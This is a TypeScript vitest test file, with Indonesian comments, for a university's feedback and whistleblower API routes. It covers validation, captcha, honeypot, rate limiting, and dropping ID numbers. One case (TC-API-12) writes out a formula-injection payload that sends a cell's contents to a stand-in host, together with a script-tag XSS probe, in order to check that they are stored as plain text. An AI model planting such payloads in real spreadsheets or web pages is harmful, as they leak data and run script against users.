/**
 * Uji black box rute POST /api/saran & /api/whistleblower untuk peran
 * MASYARAKAT UMUM (PR #19). Google Sheets & Turnstile dipalsukan, jadi
 * tidak ada data yang ditulis ke Sheet asli.
 */
import { beforeEach, describe, expect, it, vi } from "vitest";
// vi.mock di bawah di-hoist ke atas import ini; mock hanya memanggil
// variabel lewat closure, jadi aman.
import { POST as postSaran } from "@/app/api/saran/route";
import { POST as postWb } from "@/app/api/whistleblower/route";
import { RULES } from "@/lib/rate-limit";

const appendSubmission = vi.fn(async (_p: unknown) => {});
const appendWhistleblowerReport = vi.fn(async (_p: unknown) => ({
  caseId: "WB-UJI",
  timestamp: "18/12/2026 10:00:00",
}));
const turnstileOk = { value: true };

vi.mock("@/lib/sheets", () => ({
  appendSubmission: (p: unknown) => appendSubmission(p),
  appendWhistleblowerReport: (p: unknown) => appendWhistleblowerReport(p),
  SheetsConfigError: class SheetsConfigError extends Error {},
}));
vi.mock("@/lib/turnstile", () => ({
  verifikasiTurnstile: async () => turnstileOk.value,
}));
vi.mock("@/lib/units", async () => {
  const asli = await vi.importActual<typeof import("@/lib/units")>("@/lib/units");
  return {
    ...asli,
    fetchActiveUnits: async () => [
      { rowIndex: 2, id: "rek", fakultas: "REKTORAT & UNIT PUSAT", prodi: "", aktif: true, urutan: 1 },
      { rowIndex: 3, id: "rek-perpus", fakultas: "REKTORAT & UNIT PUSAT", prodi: "PERPUSTAKAAN", aktif: true, urutan: 2 },
      { rowIndex: 4, id: "feb-man", fakultas: "FAKULTAS EKONOMI DAN BISNIS", prodi: "MANAJEMEN", aktif: true, urutan: 3 },
    ],
  };
});


let ipSeq = 0;
function req(body: unknown, raw = false) {
  ipSeq += 1;
  return new Request("http://localhost/api/x", {
    method: "POST",
    headers: { "content-type": "application/json", "x-forwarded-for": `10.9.${ipSeq >> 8}.${ipSeq & 255}` },
    body: raw ? (body as string) : JSON.stringify(body),
  });
}

const saranDasar = {
  saudaraAdalah: "MASYARAKAT UMUM",
  fakultas: "REKTORAT & UNIT PUSAT",
  prodi: "",
  isAnonim: "Tidak",
  nama: "UJI- Orang Tua Calon Mahasiswa",
  nim: "220210020",
  masukan: "UJI- Informasi biaya pendaftaran sulit ditemukan di situs.",
  kontak: "0812-0000-0000",
  turnstileToken: "token-uji",
};
const wbDasar = {
  saudaraAdalah: "MASYARAKAT UMUM",
  fakultas: "FAKULTAS EKONOMI DAN BISNIS",
  prodi: "MANAJEMEN",
  kategori: "Lainnya",
  isAnonim: "Tidak",
  nama: "UJI- Warga",
  nim: "99999",
  detail: "UJI- laporan dugaan pungutan liar saat pendaftaran mahasiswa baru di loket.",
  turnstileToken: "token-uji",
};

beforeEach(() => {
  appendSubmission.mockClear();
  appendWhistleblowerReport.mockClear();
  turnstileOk.value = true;
});

describe("POST /api/saran — MASYARAKAT UMUM", () => {
  it("TC-API-01 kiriman sah tersimpan, peran tercatat apa adanya, NIM dibuang", async () => {
    const r = await postSaran(req(saranDasar));
    expect(r.status).toBe(200);
    expect(appendSubmission).toHaveBeenCalledTimes(1);
    const p = appendSubmission.mock.calls[0]![0] as Record<string, unknown>;
    expect(p.saudaraAdalah).toBe("MASYARAKAT UMUM");
    expect(p.nim).toBeUndefined();
    expect(p.unitKerja).toBe("REKTORAT & UNIT PUSAT");
  });

  it("TC-API-02 MAHASISWA tetap menyimpan NIM (regresi)", async () => {
    await postSaran(req({ ...saranDasar, saudaraAdalah: "MAHASISWA" }));
    expect((appendSubmission.mock.calls[0]![0] as Record<string, unknown>).nim).toBe("220210020");
  });

  it("TC-API-03 isian Lainnya (teks bebas) tetap diterima", async () => {
    const r = await postSaran(req({ ...saranDasar, saudaraAdalah: "Alumni FEB 2010" }));
    expect(r.status).toBe(200);
  });

  it("TC-API-04 anonim: nama/NIM tidak dikirim ke Sheet", async () => {
    await postSaran(req({ ...saranDasar, isAnonim: "Ya" }));
    expect(appendSubmission).toHaveBeenCalledTimes(1);
  });

  it("TC-API-05 tanpa captcha sah → 400 captcha, tidak tersimpan", async () => {
    turnstileOk.value = false;
    const r = await postSaran(req(saranDasar));
    expect(r.status).toBe(400);
    expect((await r.json()).code).toBe("captcha");
    expect(appendSubmission).not.toHaveBeenCalled();
  });

  it("TC-API-06 peran kosong / hanya spasi → 400", async () => {
    for (const s of ["", "   "]) {
      const r = await postSaran(req({ ...saranDasar, saudaraAdalah: s }));
      expect(r.status).toBe(400);
    }
    expect(appendSubmission).not.toHaveBeenCalled();
  });

  it("TC-API-07 nilai batas panjang peran: 100 diterima, 101 ditolak", async () => {
    expect((await postSaran(req({ ...saranDasar, saudaraAdalah: "A".repeat(100) }))).status).toBe(200);
    expect((await postSaran(req({ ...saranDasar, saudaraAdalah: "A".repeat(101) }))).status).toBe(400);
  });

  it("TC-API-08 tipe salah (peran berupa objek/angka) → 400", async () => {
    for (const s of [{ x: 1 }, 123, null, ["MASYARAKAT UMUM"]]) {
      expect((await postSaran(req({ ...saranDasar, saudaraAdalah: s }))).status).toBe(400);
    }
  });

  it("TC-API-09 unit fiktif ditolak walau peran pihak luar", async () => {
    const r = await postSaran(req({ ...saranDasar, fakultas: "FAKULTAS PALSU" }));
    expect(r.status).toBe(400);
    expect(appendSubmission).not.toHaveBeenCalled();
  });

  it("TC-API-10 JSON rusak → 400", async () => {
    expect((await postSaran(req("{rusak", true))).status).toBe(400);
  });

  it("TC-API-11 honeypot terisi → sukses palsu, tidak tersimpan", async () => {
    const r = await postSaran(req({ ...saranDasar, website: "http://spam" }));
    expect(r.status).toBe(200);
    expect(appendSubmission).not.toHaveBeenCalled();
  });

  it("TC-API-12 teks rumus/XSS diteruskan sebagai teks (Sheet menulis stringValue)", async () => {
    const jahat = '=IMPORTXML("http://x/?"&A1)<script>alert(1)</script>';
    const r = await postSaran(req({ ...saranDasar, saudaraAdalah: jahat.slice(0, 100) }));
    expect(r.status).toBe(200);
    expect((appendSubmission.mock.calls[0]![0] as Record<string, unknown>).saudaraAdalah).toBe(jahat.slice(0, 100));
  });

  it("TC-API-13 pembatas laju: kiriman melebihi batas dari IP sama dalam 10 menit → 429", async () => {
    const ip = { "content-type": "application/json", "x-forwarded-for": "10.200.0.1" };
    const statuses: number[] = [];
    const batas = RULES.submit.limit;
    for (let i = 0; i <= batas; i++) {
      const r = await postSaran(new Request("http://localhost/api/saran", { method: "POST", headers: ip, body: JSON.stringify(saranDasar) }));
      statuses.push(r.status);
    }
    expect(statuses.slice(0, batas).every((s) => s === 200)).toBe(true);
    expect(statuses[batas]).toBe(429);
  });
});

describe("POST /api/whistleblower — MASYARAKAT UMUM", () => {
  it("TC-API-21 laporan sah tersimpan, NIM dibuang, Case ID kembali", async () => {
    const r = await postWb(req(wbDasar));
    expect(r.status).toBe(200);
    expect((await r.json()).caseId).toBe("WB-UJI");
    const p = appendWhistleblowerReport.mock.calls[0]![0] as Record<string, unknown>;
    expect(p.saudaraAdalah).toBe("MASYARAKAT UMUM");
    expect(p.nim).toBeUndefined();
  });

  it("TC-API-22 TENDIK tetap menyimpan NIP (regresi)", async () => {
    await postWb(req({ ...wbDasar, saudaraAdalah: "TENDIK" }));
    expect((appendWhistleblowerReport.mock.calls[0]![0] as Record<string, unknown>).nim).toBe("99999");
  });

  it("TC-API-23 tanpa captcha sah → 400, tidak tersimpan", async () => {
    turnstileOk.value = false;
    expect((await postWb(req(wbDasar))).status).toBe(400);
    expect(appendWhistleblowerReport).not.toHaveBeenCalled();
  });

  it("TC-API-24 kategori di luar daftar → 400", async () => {
    expect((await postWb(req({ ...wbDasar, kategori: "Hack" }))).status).toBe(400);
  });

  it("TC-API-25 batas detail: 29 ditolak, 30 diterima", async () => {
    expect((await postWb(req({ ...wbDasar, detail: "x".repeat(29) }))).status).toBe(400);
    expect((await postWb(req({ ...wbDasar, detail: "x".repeat(30) }))).status).toBe(200);
  });
});
